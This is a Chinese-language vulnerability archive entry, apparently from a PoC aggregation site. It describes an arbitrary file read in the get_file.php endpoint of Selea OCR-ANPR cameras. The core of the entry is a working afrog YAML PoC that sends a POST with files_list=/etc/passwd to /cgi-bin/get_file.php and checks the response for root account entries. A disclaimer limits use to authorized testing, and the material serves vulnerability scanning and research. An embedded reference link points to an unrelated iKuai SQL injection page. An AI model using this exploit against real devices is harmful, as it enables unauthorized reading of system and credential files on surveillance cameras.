---
title: 'selea-targa-camera-read-file: Selea OCR-ANPR摄像机 get_file.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Selea OCR ANPR摄像机
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/selea-targa-camera-read-file.yaml
biupoc_url: https://poc.biu.life/ti/dwJglvQdNm6Er-kyUnuNzRAHlerUFXha9Bcgw_0dSU7awGk_xIslv5alPRVRjqyz3i003EZu06SSfradn3ymede7M5kUI8bgfzhtMmXGMBcbyYYzB1JzVANjFNl7SNFb5KnlH5zzD8HNLy9KaMiyf3tR
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/Selea%20OCR-ANPR%E6%91%84%E5%83%8F%E6%9C%BA%20get_file.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/Selea/Selea%20OCR-ANPR%E6%91%84%E5%83%8F%E6%9C%BA%20SeleaCamera%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.exploit-db.com/exploits/49456
- https://nvd.nist.gov/vuln/detail/CVE-2025-34022
- https://securityonline.info/critical-anpr-camera-flaw-cve-2025-34022-cvss-9-3-exposes-selea-targa-devices-poc-available-no-vendor-response/
---

# selea-targa-camera-read-file: Selea OCR-ANPR摄像机 get_file.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dwJglvQdNm6Er-kyUnuNzRAHlerUFXha9Bcgw_0dSU7awGk_xIslv5alPRVRjqyz3i003EZu06SSfradn3ymede7M5kUI8bgfzhtMmXGMBcbyYYzB1JzVANjFNl7SNFb5KnlH5zzD8HNLy9KaMiyf3tR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Selea OCR ANPR摄像机
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Selea OCR-ANPR摄像机 get_file.php存在 任意文件读取漏洞，通过构造特殊请求获取服务器文件"selea_httpd"

## PoC

```yaml
id: selea-targa-camera-read-file

info:
  name: Selea OCR-ANPR摄像机 get_file.php 任意文件读取漏洞
  author: zan8in
  severity: critical
  description: |
    Selea OCR-ANPR摄像机 get_file.php存在 任意文件读取漏洞，通过构造特殊请求获取服务器文件
    "selea_httpd"
  reference:
    - http://wiki.peiqi.tech/wiki/iot/iKuai/iKuai%20%E6%B5%81%E6%8E%A7%E8%B7%AF%E7%94%B1%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: POST
      path: /cgi-bin/get_file.php
      body: |
        name=test&files_list=/etc/passwd
      follow_redirects: true
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_selea-targa-camera-read-file-selea-ocr-anpr摄像机-get-file-php-任意文件读取漏洞.yaml`](../../pocs/2025/2025_selea-targa-camera-read-file-selea-ocr-anpr摄像机-get-file-php-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/selea-targa-camera-read-file.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/Selea%20OCR-ANPR%E6%91%84%E5%83%8F%E6%9C%BA%20get_file.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/Selea/Selea%20OCR-ANPR%E6%91%84%E5%83%8F%E6%9C%BA%20SeleaCamera%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.exploit-db.com/exploits/49456
- https://nvd.nist.gov/vuln/detail/CVE-2025-34022
- https://securityonline.info/critical-anpr-camera-flaw-cve-2025-34022-cvss-9-3-exposes-selea-targa-devices-poc-available-no-vendor-response/
